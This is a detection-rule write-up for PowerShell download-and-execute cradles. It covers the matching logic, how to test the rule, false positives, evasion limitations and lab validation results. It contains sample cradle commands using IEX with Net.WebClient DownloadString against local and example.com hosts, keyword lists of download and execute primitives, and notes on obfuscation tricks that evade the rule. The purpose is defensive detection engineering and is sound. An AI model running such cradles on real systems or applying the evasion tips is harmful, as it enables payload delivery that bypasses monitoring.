# PowerShell Download Cradle (Download and Execute in Memory)

| | |
|---|---|
| **MITRE ATT&CK** | T1059.001, T1105 |
| **Tactic** | Execution |
| **Severity** | High |
| **Log source** | Windows process creation events with command-line logging (EDR, Sysmon Event ID 1, or Security Event 4688) |
| **Required fields** | Image, CommandLine, ParentImage, User, OriginalFileName |
| **Rule file** | [`powershell-download-cradle.yml`](./powershell-download-cradle.yml) |
| **Status** | Validated (2026-11-26). Fired on the simulated technique in a lab. See Validation results. |

## What it detects
Detects PowerShell command lines that download content from the web and run it directly, a very common way attackers fetch and execute payloads without saving a file first.

## Detection logic
A PowerShell process (`powershell.exe` or `pwsh.exe`, matched by file name or `OriginalFileName`) whose command line contains both a download and an execution in the same command:
- Download: `DownloadString`, `DownloadData`, `DownloadFile`, `Net.WebClient`, `Invoke-WebRequest`, `Invoke-RestMethod` or `Start-BitsTransfer`.
- Execute: `IEX`, `Invoke-Expression`, or `[scriptblock]::Create`, which turns downloaded text into code.

Requiring both parts is what keeps this rule from matching every script that simply downloads a file.

## How to test
In an isolated Windows VM, run `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/test.ps1')"` against a local test file. Atomic Red Team has tests for T1059.001 that cover download cradles.

## Expected false positives and tuning
- Admin or installer scripts that download and run a script from an internal or vendor URL (for example some package-manager install one-liners).

Allow-list known install commands and the accounts or hosts that run them. Raise priority when the parent process is Office, a browser, or a script host, or when the URL is an external IP or a paste site.

## Limitations
Attackers can split the download and the execution across several commands, use encoding, or alias the commands (for example `iex` written with string tricks). The IEX match is a substring, so it can also match unrelated text; review the full command line.

- Encoded commands (`-enc` or `-EncodedCommand`), string concatenation, backticks, or a payload staged in a script file hide the keywords from the process command line. PowerShell Script Block Logging (Event 4104) records the decoded script, and network or DNS telemetry shows the download itself, so both help close the gap.
- `Invoke-Command` and the `.Invoke()` method are legitimate and common, so I did not add them as execution markers.

## Validation results
**Validated on 2026-11-26** in the lab described in [docs/lab-setup.md](../../../docs/lab-setup.md). The commands below were run by hand in an elevated PowerShell session on the test VM. The Sysmon and System logs were then exported and the rule was run against them with Chainsaw.

| Test | Command | Result |
|---|---|---|
| Attack | `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://example.com')"` | Fired, 2026-11-26 17:13:45 UTC |
| Benign control | `powershell -c "Invoke-WebRequest http://example.com -OutFile C:\lab\x.html"` | No hit (download without execution) |

The attack command errors because it tries to run a web page as code. The rule keys on the process launch and its command line, so it still fires.

Observation: the rule only sees a new `powershell.exe` process. A cradle typed into an already-open PowerShell session, or run from a script file, does not create a process with that command line, so it is not matched here. PowerShell script block logging (Event ID 4104) is the companion source for those cases.

## References
- https://attack.mitre.org/techniques/T1059/001/
- https://attack.mitre.org/techniques/T1105/
